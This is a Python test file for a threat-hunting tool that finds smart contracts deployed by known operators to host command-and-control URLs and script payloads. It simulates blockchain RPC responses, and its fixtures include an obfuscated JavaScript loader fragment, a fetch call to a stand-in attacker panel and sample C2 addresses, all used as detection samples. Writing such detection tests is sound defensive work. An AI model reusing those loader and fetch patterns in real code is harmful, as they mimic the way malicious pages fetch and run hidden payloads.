"""Deployment search: everything else a confirmed operator has deployed."""

import json

from deaddrop_hunter.bytecode import created_address, shape_of
from deaddrop_hunter.classify import extract_iocs, is_dual_use
from deaddrop_hunter.collectors import deploy_search
from deaddrop_hunter.config import Hunt, load_config, parse_config
from deaddrop_hunter.hunt import make_context, run_hunt
from deaddrop_hunter.providers import ProviderUnavailable
from deaddrop_hunter.rpc import RpcClient
from deaddrop_hunter.store import load_data

from .test_block_watch import ADMIN, GET_URL, SET_URL, TRANSFER, _abi_string, _code

OP = "0x34c15320d6e8f59f1b66f6c191aaa7f87b894b66"
HEAD = 1000
DROP = _code(GET_URL, SET_URL, ADMIN)


class WalletChain:
    """A wallet's history: tx n is mined in block (n + 1) * 10. `deploys` maps nonce -> (code, answer)."""

    def __init__(self, count, deploys, archive=True, broken=()):
        self.count, self.archive, self.broken = count, archive, set(broken)
        self.by_addr = {created_address(OP, n): v for n, v in deploys.items()}
        self.calls = []

    def __call__(self, method, url, body, headers, timeout):
        req = json.loads(body)
        m, p = req["method"], req["params"]
        self.calls.append((m, p))
        err = None
        res = None
        if m == "eth_blockNumber":
            res = hex(HEAD + 5)
        elif m == "eth_getTransactionCount":
            if p[0] != OP:
                res = "0x0"
            elif p[1] == "latest":
                res = hex(self.count)
            elif not self.archive:
                err = "missing trie node"
            else:
                res = hex(min(self.count, int(p[1], 16) // 10))
        elif m == "eth_getCode":
            if p[0] in self.broken:
                err = "boom"
            else:
                res = self.by_addr.get(p[0], ("0x", None))[0]
        elif m == "eth_call":
            answer = self.by_addr[p[0]["to"]][1]
            res, err = (answer, None) if answer else (None, "execution reverted")
        elif m == "eth_getStorageAt":
            res = "0x" + "00" * 32
        elif m == "eth_getBlockByNumber":
            n = int(p[0], 16) // 10 - 1
            res = {"timestamp": hex(1_792_000_000), "transactions": [
                {"hash": "0x" + f"{n:064x}", "from": OP.upper().replace("0X", "0x"), "to": None, "nonce": hex(n)}]}
        out = {"jsonrpc": "2.0", "id": req["id"]}
        out |= {"error": {"code": -32000, "message": err}} if err else {"result": res}
        return 200, json.dumps(out).encode()


def _cfg(**hunt):
    return parse_config({
        "chains": {"polygon": {"chain_id": 137, "rpcs": [{"url": "https://fake.invalid"}]}},
        "hunts": [{"id": "deployment-search", "kind": "deploy", "chains": ["polygon"], **hunt}],
    }, env={})


def _ctx(cfg, sim):
    def no_key(*_a):
        raise ProviderUnavailable("no key (test)")
    return make_context(cfg, rpc_factory=lambda c: RpcClient(c, transport=sim, sleep=lambda s: None),
                        etherscan_factory=no_key, dune_factory=no_key)


def _run(sim, state=None, known=(), templates=frozenset(), **hunt):
    cfg = _cfg(**hunt)
    ctx = _ctx(cfg, sim)
    ctx.known_contracts["polygon"] = set(known)
    return deploy_search.collect(ctx, cfg.hunts[0], cfg.chains["polygon"], [OP], HEAD, state or {},
                                 templates=templates, now="2026-12-27T08:00:00Z")


def _contract(address=OP, family="c2-url", evidence="decoded", operator=OP, **kw):
    return {"chain": "polygon", "address": address, "family": family, "evidence": evidence,
            "operator_wallets": [operator], "code_hash": None, "latest_value_decoded": "http://198.51.100.7/a", **kw}


def test_finds_a_deployment_with_its_real_transaction_and_date():
    sim = WalletChain(5, {3: (DROP, _abi_string("http://198.51.100.7/gate"))})
    res = _run(sim)
    (ev,) = res.events
    assert ev["contract"] == created_address(OP, 3) and ev["from"] == OP
    assert ev["new_decoded"] == "http://198.51.100.7/gate"
    assert ev["tx_hash"] == "0x" + f"{3:064x}" and ev["block"] == 40
    assert ev["timestamp"] == "2026-10-14T17:46:40Z"
    assert ev["read_at"] == "2026-12-27T08:00:00Z"      # the value is today's, not the birth value
    assert res.wallets == {OP: 5}


def test_without_history_the_date_is_unknown_not_invented():
    sim = WalletChain(1, {0: (DROP, _abi_string("http://198.51.100.7/gate"))}, archive=False)
    (ev,) = _run(sim).events
    assert ev["timestamp"] is None and ev["block"] == 0
    assert ev["tx_hash"].startswith("probe:")


def test_only_new_nonces_are_checked_next_time():
    sim = WalletChain(5, {3: (DROP, _abi_string("http://198.51.100.7/gate"))})
    assert _run(sim, {OP: 5}).events == []
    assert not [c for c in sim.calls if c[0] == "eth_getCode"]


def test_a_failed_lookup_is_retried_rather_than_skipped():
    sim = WalletChain(5, {3: (DROP, _abi_string("http://198.51.100.7/gate"))}, broken=[created_address(OP, 2)])
    res = _run(sim)
    assert res.wallets == {OP: 2}           # stop at the first address we could not check
    sim.broken.clear()
    assert len(_run(sim, res.wallets).events) == 1


def test_budget_is_respected_and_resumed():
    sim = WalletChain(10, {8: (DROP, _abi_string("http://198.51.100.7/gate"))})
    res = _run(sim, max_lookups=4)
    assert res.wallets == {OP: 4} and res.pending == 6
    res = _run(sim, res.wallets, max_lookups=6)
    assert res.wallets == {OP: 10} and len(res.events) == 1


def test_very_busy_wallets_start_from_recent_history():
    sim = WalletChain(1000, {})
    res = _run(sim, max_nonces=50)
    assert sum(c[0] == "eth_getCode" for c in sim.calls) == 50
    assert res.skipped == {OP: 950}         # reported, never silently claimed


def test_contracts_on_file_and_tokens_are_not_reported():
    a = _abi_string("http://198.51.100.7/gate")
    sim = WalletChain(2, {0: (DROP, a), 1: (_code(TRANSFER, "0badf00d"), a)})
    assert _run(sim, known=[created_address(OP, 0)]).events == []


def test_a_plain_label_is_not_reported():
    sim = WalletChain(1, {0: (_code(ADMIN, "0badf00d"), _abi_string("Steve Garrison"))})
    assert _run(sim).events == []


def test_script_payload_is_kept_whatever_the_contract_looks_like():
    js = "let w=window;let f=w['at'+'ob'];let e=w['Function'];" + "x" * 300
    sim = WalletChain(1, {0: (_code("0badf00d"), _abi_string(js))})
    (ev,) = _run(sim).events
    assert ev["new_decoded"] == js


def test_a_silent_contract_needs_a_confirmed_template():
    silent = _code(ADMIN, "0badf00d")
    sim = WalletChain(1, {0: (silent, None)})
    assert _run(sim).events == []
    (ev,) = _run(sim, templates=frozenset({shape_of(silent).code_hash})).events
    assert ev["new_raw"] is None            # stays a candidate


def test_seeds_are_confirmed_operators_only():
    cfg = parse_config({"chains": {"polygon": {}, "tron": {"type": "tron"}}, "watch_wallets": [
        {"chain": "polygon", "address": "0x" + "AA" * 20}, {"chain": "tron", "address": "Txyz"}]}, env={})
    other = "0x" + "bb" * 20
    rows = [_contract(), _contract(family="unknown", operator=other), _contract(evidence="candidate", operator=other),
            _contract(operator=other, latest_value_decoded="https://ipfs.io/ipfs/abc")]
    assert deploy_search.seed_wallets(rows, cfg) == sorted([OP, "0x" + "aa" * 20])


def test_code_in_a_payload_does_not_become_domains():
    js = "let a=window;a.top.id=document.body.me;fetch('https://evil-panel.xyz/x');var q=function(){return e.is}"
    assert {i.value for i in extract_iocs(js) if i.type == "domain"} == {"evil-panel.xyz"}


def test_shared_services_seen_in_payloads_are_not_blocklisted():
    assert is_dual_use("domain", "api.telegram.org") and is_dual_use("url", "https://base.blockscout.com/api/v2")


def test_run_hunt_expands_and_remembers(tmp_path):
    cfg = _cfg()
    (tmp_path / "contracts.json").write_text(json.dumps([_contract("0x" + "cc" * 20)]))
    sim = WalletChain(5, {3: (DROP, _abi_string("http://198.51.100.7/gate"))})
    rep = run_hunt(cfg, tmp_path, ctx=_ctx(cfg, sim), now="2026-12-27T08:00:00Z")
    assert rep.added == 1 and not rep.failed
    data = load_data(tmp_path)
    (cur,) = data["meta"]["cursors"]
    assert cur["hunt_id"] == "deployment-search" and cur["wallets"] == {OP: 5}
    assert data["contracts"][0]["address"] == created_address(OP, 3)
    assert data["events"][0]["read_at"] == "2026-12-27T08:00:00Z"


def test_shipped_config_enables_it():
    (h,) = [h for h in load_config("config/hunts.toml", env={}).hunts if h.kind == "deploy"]
    assert isinstance(h, Hunt) and "ethereum_sepolia" in h.chains and h.max_nonces > 0


def test_beer_domains_are_indicators_and_rehearsal_hosts_are_not():
    """The most active ClickFix operator on file uses .beer names, which were never extracted."""
    assert ("domain", "recrent.beer") in {(i.type, i.value) for i in extract_iocs("https://recrent.beer")}
    assert extract_iocs("https://probe.invalid/rotate") == [] and extract_iocs("test.com") == []
